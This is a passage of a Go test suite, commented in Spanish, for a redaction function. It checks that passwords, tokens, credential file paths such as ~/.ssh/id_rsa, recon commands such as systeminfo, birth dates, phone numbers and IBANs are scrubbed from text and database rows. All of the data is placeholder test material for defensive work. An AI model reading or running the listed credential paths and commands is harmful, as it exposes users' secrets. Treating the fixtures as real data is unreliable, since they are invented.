		{"xml password", `<password>xmlsecret1</password>`, []string{"xmlsecret1"}},
		{"xml token", `<token>xmlsecret2</token>`, []string{"xmlsecret2"}},
		{"xml api-key", `<api-key>xmlsecret3</api-key>`, []string{"xmlsecret3"}},
		{"xml secret", `<secret>xmlsecret4</secret>`, []string{"xmlsecret4"}},
		{"xml credential", `<credential>xmlsecret5</credential>`, []string{"xmlsecret5"}},
		{"xml auth", `<auth>xmlsecret6</auth>`, []string{"xmlsecret6"}},
		{"xml anidado", `<config><password attr="x">xmlsecret7</password></config>`, []string{"xmlsecret7"}},
		{"xml namespace", `<ns:password>xmlsecret8</ns:password>`, []string{"xmlsecret8"}},
		{"xml segmentado", `<db-password>xmlsecret9</db-password>`, []string{"xmlsecret9"}},
		{"xml camel", `<accessToken>xmlsecret10</accessToken>`, []string{"xmlsecret10"}},
		{"xml mayusculas", `<Password>xmlsecret11</Password>`, []string{"xmlsecret11"}},
		{"xml cdata", `<password><![CDATA[xmlsecret12]]></password>`, []string{"xmlsecret12"}},
		{"xml sin cerrar", `<password>xmlsecret13`, []string{"xmlsecret13"}},
		{"xml autocerrado attr", `<token value="xmlsecret14"/>`, []string{"xmlsecret14"}},
		{"xml entidad", `&lt;password&gt;xmlsecret15&lt;/password&gt;`, []string{"xmlsecret15"}},
		{"xml entidad anidado", `&lt;config&gt;&lt;token&gt;xmlsecret16&lt;/token&gt;&lt;/config&gt;`, []string{"xmlsecret16"}},
		{"xml username", `<username>alice.smith</username>`, []string{"alice.smith"}},
		{"xml birth date", `<birth_date>1990-01-15</birth_date>`, []string{"1990-01-15"}},
		{"xml dob", `<dob>1990-01-15</dob>`, []string{"1990-01-15"}},
		{"appsettings", `<add key="api_key" value="appsettingssecret1"/>`, []string{"appsettingssecret1"}},
		{"appsettings inverso", `<add value="appsettingssecret2" key="client_secret"/>`, []string{"appsettingssecret2"}},
		{"home config credentials", `$HOME/.config/app/credentials`, []string{"$HOME", ".config", "credentials"}},
		{"home documents", `$HOME/Documents/secret.txt`, []string{"$HOME", "secret.txt"}},
		{"home llaves ssh", `${HOME}/.ssh/id_rsa`, []string{"HOME", "id_rsa"}},
		{"xdg config", `$XDG_CONFIG_HOME/app/config.toml`, []string{"XDG_CONFIG_HOME", "config.toml"}},
		{"env powershell", `$env:APPDATA\app\config.json`, []string{"APPDATA", "config.json"}},
		{"userprofile documents", `%USERPROFILE%\Documents\secret.txt`, []string{"USERPROFILE", "secret.txt"}},
		{"appdata", `%APPDATA%\app\config.json`, []string{"APPDATA", "config.json"}},
		{"localappdata", `%LOCALAPPDATA%\Temp\cache.bin`, []string{"LOCALAPPDATA", "cache.bin"}},
		{"home windows", `%HOME%\secret.txt`, []string{"%HOME%", "secret.txt"}},
		{"temp windows", `%TEMP%\a.txt %TMP%\b.txt`, []string{"%TEMP%", "%TMP%", "a.txt", "b.txt"}},
		{"programfiles", `%ProgramFiles%\app\app.exe`, []string{"ProgramFiles", "app.exe"}},
		{"programfiles x86", `%ProgramFiles(x86)%\app\app.exe`, []string{"ProgramFiles", "app.exe"}},
		{"systemroot", `%SystemRoot%\System32\cmd.exe`, []string{"SystemRoot", "cmd.exe"}},
		{"windir slash", `%windir%/System32/config`, []string{"windir", "System32"}},
		{"userprofile slash", `%USERPROFILE%/Documents/secret.txt`, []string{"USERPROFILE", "secret.txt"}},
		{"userprofile espacios", `%USERPROFILE%\My Documents\secret file.txt`, []string{"USERPROFILE", "Documents", "secret file"}},
		{"home espacios", `$HOME/My Documents/secret.txt`, []string{"$HOME", "Documents", "secret.txt"}},
		{"service account json", `service-account.json`, []string{"service-account"}},
		{"service account path", `config/service-account.json`, []string{"service-account"}},
		{"firebase adminsdk", `firebase-adminsdk-abc123.json`, []string{"firebase-adminsdk"}},
		{"app credentials json", `app-credentials.json`, []string{"credentials.json"}},
		{"systeminfo desnudo", `systeminfo`, []string{"systeminfo"}},
		{"ipconfig desnudo", `ipconfig`, []string{"ipconfig"}},
		{"systeminfo al final", `ejecuta systeminfo`, []string{"systeminfo"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

// Birth dates, formatted phones and IBANs must not survive, including
// siblings; short legitimate numbers must.
func TestRedactionBirthPhoneIBANLeaksAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"birth_date", `birth_date=1990-01-15`, []string{"1990-01-15"}},
		{"dob", `dob=1990-01-15`, []string{"1990-01-15"}},
		{"date_of_birth", `date_of_birth: 1990-01-15`, []string{"1990-01-15"}},
		{"birthDate camel", `birthDate=1990-01-15`, []string{"1990-01-15"}},
		{"dateOfBirth camel", `dateOfBirth=1990-01-15`, []string{"1990-01-15"}},
		{"birth_date json", `{"birth_date":"1990-01-15"}`, []string{"1990-01-15"}},
		{"dob json", `{"dob":"1990-01-15"}`, []string{"1990-01-15"}},
		{"dob json escapado", `{\"dob\":\"1990-01-15\"}`, []string{"1990-01-15"}},
		{"birth_date espacio", `birth_date 1990-01-15`, []string{"1990-01-15"}},
		{"dob espacio", `dob 1990-01-15`, []string{"1990-01-15"}},
		{"birth_date query", `https://app.example/x?birth_date=1990-01-15&ok=1`, []string{"1990-01-15"}},
		{"dob pct", `dob%3D1990-01-15`, []string{"1990-01-15"}},
		{"fecha nacimiento", `fecha_de_nacimiento=1990-01-15`, []string{"1990-01-15"}},
		{"data nascimento", `data_de_nascimento=1990-01-15`, []string{"1990-01-15"}},
		{"telefono br intl", `+55 51 99999-8888`, []string{"99999-8888", "51"}},
		{"telefono br intl parentesis", `+55 (51) 99999-8888`, []string{"99999-8888"}},
		{"telefono br parentesis", `(51) 99999-8888`, []string{"99999-8888"}},
		{"telefono br ddd", `51 99999-8888`, []string{"99999-8888"}},
		{"telefono br fijo", `(51) 3333-4444`, []string{"3333-4444"}},
		{"telefono br movil desnudo", `99999-8888`, []string{"99999-8888"}},
		{"telefono intl desnudo", `+551999998888`, []string{"551999998888"}},
		{"telefono us", `+1 415 555 0132`, []string{"415", "0132"}},
		{"telefono us parentesis", `(415) 555-0132`, []string{"555-0132"}},
		{"telefono uk", `+44 20 7946 0958`, []string{"7946", "0958"}},
		{"telefono es", `+34 612 34 56 78`, []string{"612", "56 78"}},
		{"telefono guiones", `+55-51-99999-8888`, []string{"99999-8888"}},
		{"telefono prefijo 00", `0055 51 99999-8888`, []string{"0055", "99999-8888"}},
		{"telefono 0800", `0800 123 4567`, []string{"0800", "4567"}},
		{"telefono contexto", `telefone: 51999998888`, []string{"51999998888"}},
		{"dos telefonos seguidos", `+55 51 99999-8888 (51) 99999-8888`, []string{"+55", "99999", "8888"}},
		{"telefono y ano", `+55 51 99999-8888`, []string{"+55", "99999"}},
		{"telefono contexto phone number", `phone number: 4155550132`, []string{"4155550132"}},
		{"whatsapp wa.me", `wa.me/5519999988888`, []string{"5519999988888"}},
		{"iban desnudo", `DE89370400440532013000`, []string{"DE89370400440532013000"}},
		{"iban espacios", `DE89 3704 0044 0532 0130 00`, []string{"DE89", "3704", "0130"}},
		{"iban minusculas", `de89370400440532013000`, []string{"de89370400440532013000"}},
		{"iban gb", `GB29 NWBK 6016 1331 9268 19`, []string{"GB29", "NWBK", "9268"}},
		{"iban fr", `FR1420041010050500013M02606`, []string{"FR1420041010050500013M02606"}},
		{"iban be palabra despues", `BE68 5390 0754 7034 bank`, []string{"BE68", "5390", "7034"}},
		{"iban clave", `iban=DE89370400440532013000`, []string{"DE89370400440532013000"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

// Minor observations: legitimate phrases around the new patterns survive.
func TestRedactionPreservesMinorObservationPhrases(t *testing.T) {
	for _, in := range []string{
		"ssh key authentication guide",
		"ssh config file location",
		"ssh tunnel setup",
		"output of systeminfo",
		"systeminfo vs ipconfig",
		"passport renewal appointment",
		"passport appointment tomorrow",
		"$HOME",
		"%USERPROFILE%",
		"<author>alice</author>",
		"<tokenizer>fast</tokenizer>",
		"adobe reader update",
		`{"adobe":"reader"}`,
		"dob policy review",
		"birth_date field is required",
		"phone number policy",
		"tel 1234",
		"versión 1.2.3 puerto 8080 año 2026 fecha 2026-12-19 código 123456 pedido 12345",
		"100% de descuento en 2026",
		"50% increase/decrease ratio",
		"$x/y ratio",
		"precio $5/day",
		"version AB12 3456 7890 1234 build",
		"guarda en %APPDATA%\\app\\config.json por favor",
		"revisa $HOME/.config/app/credentials cuando puedas",
	} {
		got := RedactJevText(in)
		switch in {
		case "guarda en %APPDATA%\\app\\config.json por favor":
			if got != "guarda en [REDACTADO] por favor" {
				t.Errorf("ruta env en frase: %q -> %q", in, got)
			}
		case "revisa $HOME/.config/app/credentials cuando puedas":
			if got != "revisa [REDACTADO] cuando puedas" {
				t.Errorf("ruta env en frase: %q -> %q", in, got)
			}
		default:
			if got != in {
				t.Errorf("texto legítimo redactado: %q -> %q", in, got)
			}
		}
	}
	if got := RedactJevText("ssh user@host.example.com"); got != "[REDACTADO]" {
		t.Fatalf("ssh user@host no redactado: %q", got)
	}
	if got := RedactJevText("passport BR1234567"); strings.Contains(got, "BR1234567") {
		t.Fatalf("passport <valor> se reabrió: %q", got)
	}
}

// Malformed legacy rows carrying XML/env/birth/phone/IBAN patterns must
// fall on Open in events/attempts/learning/reviews/assistant/security.
func TestLegacyMalformedXMLPhoneIBANFallOnOpen(t *testing.T) {
	ctx := context.Background()
	path := filepath.Join(t.TempDir(), "nexus.db")
	store, err := Open(path)
	if err != nil {
		t.Fatal(err)
	}
	payload := `{"question":"<password>xmlsecret1</password> <token>xmlsecret2</token> $HOME/.config/app/credentials %USERPROFILE%\Documents\secret.txt birth_date=1990-01-15 dob=1990-01-15 +55 51 99999-8888 DE89370400440532013000 DE89 3704 0044 0532 0130 00 service-account.json systeminfo BR970036030500001000979549314 BR97 0036 0305 0000 1000 9795 4931 4 DE89.3704.0044.0532.0130.00 (51)999998888 51 9 9999-8888 +54 9 11 1234-5678 &quot;password&quot;:&quot;entitysecret1&quot; fecha_nacimiento: 15/01/1990 born on 1990-01-15 %HOMEDRIVE%%HOMEPATH%\secret.txt",`
	nowRaw := stamp(time.Now().UTC())
	stmts := []struct {
		query string
		args  []any
	}{
		{`INSERT INTO telemetry_events(id,project_id,run_id,step_id,session_id,kind,actor,ref_id,decision,created_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"ev-" + payload, payload, payload, payload, payload, payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO telemetry_step_attempts(id,run_id,step_id,project_id,plan_id,status,model_used,created_at) VALUES(?,?,?,?,?,?,?,?)`,
			[]any{"at-" + payload, payload, payload, payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO jev_learning_outcomes(decision_id,decision_type,project_id,question,options,choice,created_at) VALUES(?,?,?,?,?,?,?)`,
			[]any{"learn-" + payload, "step", payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO telemetry_plan_reviews(id,plan_id,project_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"review-" + payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO assistant_permission_audits(id,project_id,session_id,record,created_at) VALUES(?,?,?,?,?)`,
			[]any{"assist-" + payload, payload, payload, payload, nowRaw}},
		{`INSERT INTO security_permission_audits(id,project_id,run_id,step_id,session_id,request_id,record,human_decision,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?,?,?)`,
			[]any{"sec-" + payload, payload, payload, payload, payload, payload, payload, payload, nowRaw, nowRaw}},
	}
	for _, st := range stmts {
		if _, err := store.db.ExecContext(ctx, st.query, st.args...); err != nil {
			t.Fatal(err)
		}
	}
	if err := store.Close(); err != nil {
		t.Fatal(err)
	}
	store, err = Open(path)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	queries := []string{
		`SELECT id || project_id || run_id || step_id || session_id || kind || actor || ref_id || decision FROM telemetry_events`,
		`SELECT id || run_id || step_id || project_id || plan_id || status || model_used FROM telemetry_step_attempts`,
		`SELECT decision_id || project_id || question || options || choice FROM jev_learning_outcomes`,
		`SELECT id || plan_id || project_id || record FROM telemetry_plan_reviews`,
		`SELECT id || project_id || session_id || record FROM assistant_permission_audits`,
		`SELECT id || project_id || run_id || step_id || session_id || request_id || record || human_decision FROM security_permission_audits`,
	}
	forbidden := []string{
		"xmlsecret1", "xmlsecret2", "$HOME", "USERPROFILE", "secret.txt",
		"1990-01-15", "99999-8888", "DE89370400440532013000", "3704",
		"service-account", "systeminfo", "BR970036030500001000979549314",
		"9795", "4931", "999998888", "1234-5678", "entitysecret1",
		"15/01/1990", "HOMEDRIVE", "HOMEPATH",
	}
	for _, q := range queries {
		raw := dumpTableText(t, store, q)
		for _, f := range forbidden {
			if strings.Contains(raw, f) {
				t.Fatalf("legacy malformado conservó %q con %s: %s", f, q, raw)
			}
		}
	}
}

// Round 5: BR/dotted IBANs, BR mobile without hyphen and split-9
// international mobiles, entity-encoded JSON secrets, Spanish/Portuguese
// birth-date keys and chained Windows env vars must not survive.
func TestRedactionRound5LeaksAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"iban br entero", `BR970036030500001000979549314`, []string{"BR970036030500001000979549314", "979549314"}},
		{"iban br espacios", `BR97 0036 0305 0000 1000 9795 4931 4`, []string{"BR97", "0036", "9795", "4931"}},
		{"iban br guiones", `BR97-0036-0305-0000-1000-9795-4931-4`, []string{"BR97", "0036", "9795", "4931"}},
		{"iban br puntos", `BR97.0036.0305.0000.1000.9795.4931.4`, []string{"BR97", "0036", "9795", "4931"}},
		{"iban br minusculas", `br97 0036 0305 0000 1000 9795 4931 4`, []string{"br97", "9795", "4931"}},
		{"iban de puntos", `DE89.3704.0044.0532.0130.00`, []string{"DE89", "3704", "0130"}},
		{"iban gb puntos", `GB29.NWBK.6016.1331.9268.19`, []string{"GB29", "NWBK", "9268"}},
		{"iban mixto", `DE89 3704.0044-0532 0130.00`, []string{"DE89", "3704", "0130"}},
		{"telefono br parentesis sin guion", `(51)999998888`, []string{"999998888", "51"}},
		{"telefono br parentesis espacio sin guion", `(51) 999998888`, []string{"999998888", "51"}},
		{"telefono br ddd sin guion", `51 999998888`, []string{"999998888"}},
		{"telefono br 9 separado", `51 9 9999-8888`, []string{"9999-8888"}},
		{"telefono br intl 9 separado", `+55 51 9 9999-8888`, []string{"+55", "9999-8888"}},
		{"telefono ar intl 9", `+54 9 11 1234-5678`, []string{"+54", "1234-5678"}},
		{"telefono br parentesis 9 separado", `(51) 9 9999-8888`, []string{"9999-8888"}},
		{"telefono br guion sin guion movil", `51-999998888`, []string{"999998888"}},
		{"telefono br intl sin guion", `+55 51 999998888`, []string{"+55", "999998888"}},
		{"telefono br 00 sin guion", `0055 51 999998888`, []string{"0055", "999998888"}},
		{"telefono br intl parentesis 9", `+55 (51) 9 9999-8888`, []string{"+55", "9999-8888"}},
		{"telefono br intl 9 espacios", `+55 51 9 9999 8888`, []string{"+55", "9999"}},
		{"telefono ar 00 9", `0054 9 11 1234-5678`, []string{"0054", "1234-5678"}},
		{"telefono mx intl 1", `+52 1 55 1234 5678`, []string{"+52", "1234"}},
		{"telefono br otro ddd sin guion", `(11)987654321`, []string{"987654321"}},
		{"telefono br movil 9 separado desnudo", `9 9999-8888`, []string{"9999-8888"}},
		{"telefono br intl ddd movil juntos", `+55 51999998888`, []string{"+55", "51999998888"}},
		{"telefono ar intl abonado junto", `+54 9 1112345678`, []string{"+54", "1112345678"}},
		{"json entidad quot", `&quot;password&quot;:&quot;entitysecret1&quot;`, []string{"entitysecret1"}},
		{"json entidad numerica", `&#34;password&#34;:&#34;entitysecret2&#34;`, []string{"entitysecret2"}},
		{"json entidad hex", `&#x22;api_key&#x22;:&#x22;entitysecret3&#x22;`, []string{"entitysecret3"}},
		{"json entidad apos", `&apos;password&apos;:&apos;entitysecret4&apos;`, []string{"entitysecret4"}},
		{"json entidad apos numerica", `&#39;token&#39;:&#39;entitysecret5&#39;`, []string{"entitysecret5"}},
		{"json entidad apos hex", `&#x27;secret&#x27;:&#x27;entitysecret6&#x27;`, []string{"entitysecret6"}},
		{"json entidad frase", `&quot;db_password&quot; : &quot;entity secret phrase&quot;`, []string{"entity secret", "phrase"}},
		{"json entidad valor desnudo", `&quot;password&quot;:123456`, []string{"123456"}},
		{"json entidad dob", `&quot;dob&quot;:&quot;1990-01-15&quot;`, []string{"1990-01-15"}},
		{"json entidad user id", `&quot;user_id&quot;:&quot;entitysecret7&quot;`, []string{"entitysecret7"}},
		{"json entidad mixta", `&quot;password&#34;:&apos;entitysecret8&#39;`, []string{"entitysecret8"}},
		{"json entidad colon", `&quot;password&quot;&#58;&quot;entitysecret9&quot;`, []string{"entitysecret9"}},
		{"json entidad anidada", `{"x":"&quot;password&quot;:&quot;entitysecret10&quot;"}`, []string{"entitysecret10"}},
		{"json entidad sin cerrar", `&quot;password&quot;:&quot;entitysecret11`, []string{"entitysecret11"}},
		{"json entidad doble", `&amp;quot;password&amp;quot;:&amp;quot;entitysecret12&amp;quot;`, []string{"entitysecret12"}},
		{"clave valor entidad", `password:&quot;entity secret phrase&quot;`, []string{"entity secret", "phrase"}},
		{"fecha nacimiento sin de", `fecha_nacimiento: 15/01/1990`, []string{"15/01/1990"}},
		{"data nascimento sin de", `data_nascimento: 15/01/1990`, []string{"15/01/1990"}},
		{"nacimiento igual", `nacimiento=15/01/1990`, []string{"15/01/1990"}},
		{"nascimento igual", `nascimento=15/01/1990`, []string{"15/01/1990"}},
		{"born igual", `born=1990-01-15`, []string{"1990-01-15"}},
		{"born on iso", `born on 1990-01-15`, []string{"1990-01-15"}},
		{"born on barras", `born on 15/01/1990`, []string{"15/01/1990"}},
		{"fecha nacimiento camel", `fechaNacimiento=15/01/1990`, []string{"15/01/1990"}},
		{"data nascimento camel", `dataNascimento=15/01/1990`, []string{"15/01/1990"}},
		{"fecha de nacimiento espacios", `fecha de nacimiento: 15/01/1990`, []string{"15/01/1990"}},
		{"data de nascimento espacios", `data de nascimento: 15/01/1990`, []string{"15/01/1990"}},
		{"birth date espacios", `birth date: 1990-01-15`, []string{"1990-01-15"}},
		{"date of birth espacios", `date of birth: 1990-01-15`, []string{"1990-01-15"}},
		{"nacimiento json", `{"fecha_nacimiento":"15/01/1990"}`, []string{"15/01/1990"}},
		{"born json", `{"born":"1990-01-15"}`, []string{"1990-01-15"}},
		{"nacimiento xml", `<nacimiento>15/01/1990</nacimiento>`, []string{"15/01/1990"}},
		{"nacido el", `nacido el 15/01/1990`, []string{"15/01/1990"}},
		{"nascido em", `nascido em 15/01/1990`, []string{"15/01/1990"}},
		{"born on mes", `born on January 15, 1990`, []string{"January", "1990"}},
		{"fecha nacimiento mes", `fecha_nacimiento: 15 de enero de 1990`, []string{"enero", "1990"}},
		{"fecha nacimiento espacio", `fecha_nacimiento 15/01/1990`, []string{"15/01/1990"}},
		{"nacimiento query", `https://app.example/x?nacimiento=15/01/1990&ok=1`, []string{"15/01/1990"}},
		{"nacimiento pct", `nacimiento%3D15/01/1990`, []string{"15/01/1990"}},
		{"nacimiento entidad json", `&quot;nacimiento&quot;:&quot;15/01/1990&quot;`, []string{"15/01/1990"}},
		{"born in ano", `born in 1990`, []string{"1990"}},
		{"nacimiento en ano", `nacimiento en 1990`, []string{"1990"}},
		{"homedrive homepath", `%HOMEDRIVE%%HOMEPATH%\secret.txt`, []string{"HOMEDRIVE", "HOMEPATH", "secret.txt"}},
		{"homedrive homepath minusculas", `%homedrive%%homepath%\secret.txt`, []string{"homedrive", "homepath", "secret.txt"}},
		{"homedrive homepath slash", `%HOMEDRIVE%%HOMEPATH%/secret.txt`, []string{"HOMEDRIVE", "secret.txt"}},
		{"homedrive homepath espacios", `%HOMEDRIVE%%HOMEPATH%\My Documents\secret file.txt`, []string{"HOMEDRIVE", "Documents", "secret file"}},
		{"systemdrive homepath", `%SystemDrive%%HOMEPATH%\secret.txt`, []string{"SystemDrive", "HOMEPATH", "secret.txt"}},
		{"env encadenadas genericas", `%FOO%%BAR%\secret.txt`, []string{"FOO", "BAR", "secret.txt"}},
		{"homedrive homepath sin slash", `%HOMEDRIVE%%HOMEPATH%secret.txt`, []string{"HOMEDRIVE", "HOMEPATH", "secret.txt"}},
		{"userprofile sin slash", `%USERPROFILE%Documents\secret.txt`, []string{"USERPROFILE", "Documents", "secret.txt"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
}

// Legitimate ports/years/orders and prose around the round-5 patterns stay.
func TestRedactionRound5PreservesLegit(t *testing.T) {
	for _, in := range []string{
		"puerto 8080 año 2026 pedido 12345 código 123456",
		"pedido 51 123456789",
		"pedido 999998888",
		"código 51 99998888",
		"tel 51 1234",
		"suma +54 9 11 manzanas",
		"+55 51 9 vidas del gato",
		"version AB12.3456.7890.1234 build",
		"&quot;title&quot;:&quot;hola mundo&quot;",
		"&quot;password&quot; policy review",
		"born in Cachoeirinha",
		"born on Monday",
		"born yesterday",
		"newborn baby care",
		"fecha de nacimiento es requerida",
		"nacimiento de la empresa",
		"data de nascimento é obrigatória",
		"%HOMEDRIVE%",
		"%HOMEPATH%",
		"%HOMEDRIVE%%HOMEPATH%",
		"50%% increase/decrease ratio",
		"IBAN policy review",
		"typesafe/jev-1.14-20261014",
	} {
		if got := RedactJevText(in); got != in {
			t.Errorf("texto legítimo redactado: %q -> %q", in, got)
		}
	}
}

// Round 5 patterns must not reach the DB on the learning write path
// (outcomes, aggregates or fallbacks), and a legitimate question stays.
func TestWriteSanitizesRound5LeaksInDB(t *testing.T) {
	ctx := context.Background()
	store, err := Open(filepath.Join(t.TempDir(), "nexus.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	_, _ = store.SetTelemetryPreference(ctx, true)
	leak := `BR970036030500001000979549314 DE89.3704.0044.0532.0130.00 (51)999998888 +54 9 11 1234-5678 &quot;password&quot;:&quot;entitysecret1&quot; fecha_nacimiento: 15/01/1990 born on 1990-01-15 %HOMEDRIVE%%HOMEPATH%\secret.txt`
	legit := "puerto 8080 año 2026 pedido 12345"
	if err := store.UpsertLearningDecision(ctx, LearningDecision{
		DecisionID: "round5-1", Type: "step", ProjectID: leak,
		Question: legit, Options: map[string]string{"git": "git", "malo": leak},
		Choice: "git", Probability: 0.95, Threshold: 0.9,
		Fallback: true, FallbackReason: leak, OutcomeNote: leak,
		CreatedAt: time.Now().UTC(),
	}); err != nil {
		t.Fatal(err)
	}
	forbidden := []string{
		"BR970036030500001000979549314", "3704", "999998888",
		"1234-5678", "entitysecret1", "15/01/1990", "1990-01-15",
		"HOMEDRIVE", "HOMEPATH", "secret.txt",
	}
	for _, q := range []string{
		`SELECT decision_id || project_id || question || options || choice || fallback_reason || outcome_note FROM jev_learning_outcomes`,
		`SELECT project_id || decision_type || bucket FROM jev_calibration_aggregates`,
		`SELECT project_id || decision_type || reason FROM jev_calibration_fallbacks`,
	} {
		raw := dumpTableText(t, store, q)
		for _, f := range forbidden {
			if strings.Contains(raw, f) {
				t.Fatalf("escritura DB conservó %q con %s: %s", f, q, raw)
			}
		}
	}
	if raw := dumpTableText(t, store, `SELECT question FROM jev_learning_outcomes`); !strings.Contains(raw, legit) {
		t.Fatalf("escritura DB sobre-redactó pregunta legítima: %s", raw)
	}
}

// Round 6: IBAN group separators beyond one space (tab, NBSP, double
// space), bad-checksum IBANs whole after a key and bare at a known
// country's exact length (DE00.../DE88... moved here from the legit
// lists: a mistyped IBAN is still account PII), Brazilian phones with
// dot separators, unicode-escaped JSON secrets, and
// cumpleaños/aniversário/birthday with a complete date.
func TestRedactionRound6LeaksAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"iban tab", "DE89\t3704\t0044\t0532\t0130\t00", []string{"DE89", "3704", "0130"}},
		{"iban nbsp", "DE89\u00a03704\u00a00044\u00a00532\u00a00130\u00a000", []string{"DE89", "3704", "0130"}},
		{"iban doble espacio", `DE89  3704  0044  0532  0130  00`, []string{"DE89", "3704", "0130"}},
		{"iban espacio tab", "DE89 \t3704 0044 0532 0130 00", []string{"DE89", "3704", "0130"}},
		{"iban nbsp estrecho", "DE89\u202f3704\u202f0044\u202f0532\u202f0130\u202f00", []string{"DE89", "3704", "0130"}},
		{"iban salto de linea", "DE89 3704 0044 0532 0130\n00", []string{"DE89", "3704", "0130"}},
		{"iban clave valor entrecomillado", `IBAN: "DE88 3704 0044 0532 0130 00"`, []string{"DE88", "3704", "0130"}},
		{"iban clave checksum malo", `IBAN: DE88 3704 0044 0532 0130 00`, []string{"DE88", "3704", "0130"}},
		{"iban clave minuscula checksum malo", `iban: DE88 3704 0044 0532 0130 00`, []string{"DE88", "3704", "0130"}},
		{"iban igual checksum malo", `iban=DE88370400440532013000`, []string{"DE88370400440532013000", "3704"}},
		{"iban espacio checksum malo", `conta IBAN DE88 3704 0044 0532 0130 00 fim`, []string{"DE88", "3704", "0130"}},
		{"iban clave tab checksum malo", "IBAN: DE88\t3704\t0044\t0532\t0130\t00", []string{"DE88", "3704", "0130"}},
		{"iban clave pais desconocido", `IBAN: XX00 1234 5678 9012 3456 78`, []string{"XX00", "1234", "3456"}},
		{"iban clave es checksum malo", `iban: es92 2100 0418 4502 0005 1332`, []string{"es92", "2100", "1332"}},
		{"iban es pelado checksum malo", `ES92 2100 0418 4502 0005 1332`, []string{"ES92", "2100", "1332"}},
		{"iban es electronico checksum malo", `ES9221000418450200051332`, []string{"ES9221000418450200051332", "1332"}},
		{"iban es nbsp checksum malo", "ES92\u00a02100\u00a00418\u00a04502\u00a00005\u00a01332", []string{"ES92", "2100", "1332"}},
		{"iban de00 pelado", `DE00370400440532013000`, []string{"DE00370400440532013000"}},
		{"iban de88 puntos pelado", `DE88.3704.1111.2222.3333.44`, []string{"DE88", "3704", "3333"}},
		{"telefono br puntos parentesis", `(51) 99999.8888`, []string{"99999.8888", "51"}},
		{"telefono br puntos ddd", `51.99999.8888`, []string{"99999.8888"}},
		{"telefono br fijo puntos", `(51) 3333.4444`, []string{"3333.4444"}},
		{"telefono br puntos contexto", `telefone: (51) 99999.8888`, []string{"99999.8888"}},
		{"telefono br puntos contexto sin dos puntos", `telefone (51) 99999.8888`, []string{"99999.8888"}},
		{"telefono br puntos celular", `celular (51) 99999.8888`, []string{"99999.8888"}},
		{"telefono br puntos ddd espacio", `51 99999.8888`, []string{"99999.8888"}},
		{"telefono br movil puntos desnudo", `99999.8888`, []string{"99999.8888"}},
		{"telefono br fijo puntos ddd", `51.3333.4444`, []string{"3333.4444"}},
		{"telefono br puntos tras parentesis", `(51).99999.8888`, []string{"99999.8888"}},
		{"telefono br 9 separado puntos", `(51) 9 9999.8888`, []string{"9999.8888"}},
		{"json unicode", `{\u0022password\u0022:\u0022unicodesecret1\u0022}`, []string{"unicodesecret1"}},
		{"json unicode apostrofo", `{\u0027password\u0027:\u0027unicodesecret2\u0027}`, []string{"unicodesecret2"}},
		{"json unicode api key", `{\u0022api_key\u0022:\u0022unicodesecret3\u0022}`, []string{"unicodesecret3"}},
		{"json unicode valor desnudo", `{\u0022password\u0022:123456}`, []string{"123456"}},
		{"json unicode frase", `{\u0022password\u0022:\u0022correct horse battery\u0022}`, []string{"correct horse", "battery"}},
		{"json unicode mixto", `{"\u0022password\u0022:\u0022unicodesecret4\u0022}`, []string{"unicodesecret4"}},
		{"json unicode doble escape", `{\\u0022password\\u0022:\\u0022unicodesecret5\\u0022}`, []string{"unicodesecret5"}},
		{"clave unicode igual", `password\u003dunicodesecret6`, []string{"unicodesecret6"}},
		{"json unicode dos puntos", `{\u0022password\u003a\u0022unicodesecret8\u0022}`, []string{"unicodesecret8"}},
		{"clave unicode letra", `\u0070assword=unicodesecret7`, []string{"unicodesecret7"}},
		{"cumpleanos fecha", `cumpleaños: 15/01/1990`, []string{"15/01/1990"}},
		{"cumpleanos mes", `cumpleaños 15 de enero de 1990`, []string{"enero", "1990"}},
		{"cumpleanos es el", `mi cumpleaños es el 15/01/1990`, []string{"15/01/1990"}},
		{"cumpleanos sin tilde", `cumpleanos: 15/01/1990`, []string{"15/01/1990"}},
		{"aniversario fecha", `aniversário: 15/01/1990`, []string{"15/01/1990"}},
		{"aniversario mes", `aniversário em 15 de janeiro de 1990`, []string{"janeiro", "1990"}},
		{"aniversario sin tilde", `aniversario: 15/01/1990`, []string{"15/01/1990"}},
		{"birthday mes", `birthday: January 15, 1990`, []string{"January", "1990"}},
		{"birthday iso", `birthday 1990-01-15`, []string{"1990-01-15"}},
		{"birthday is", `my birthday is January 15, 1990`, []string{"January", "1990"}},
		{"birthday dia mes", `birthday: 15 January 1990`, []string{"January", "1990"}},
		{"birthday json", `{"birthday":"1990-01-15"}`, []string{"1990-01-15"}},
		{"cumpleanos json", `{"cumpleaños":"15/01/1990"}`, []string{"15/01/1990"}},
		{"birthday entidad json", `&quot;birthday&quot;:&quot;1990-01-15&quot;`, []string{"1990-01-15"}},
		{"birthday json escapado", `{\"birthday\":\"1990-01-15\"}`, []string{"1990-01-15"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
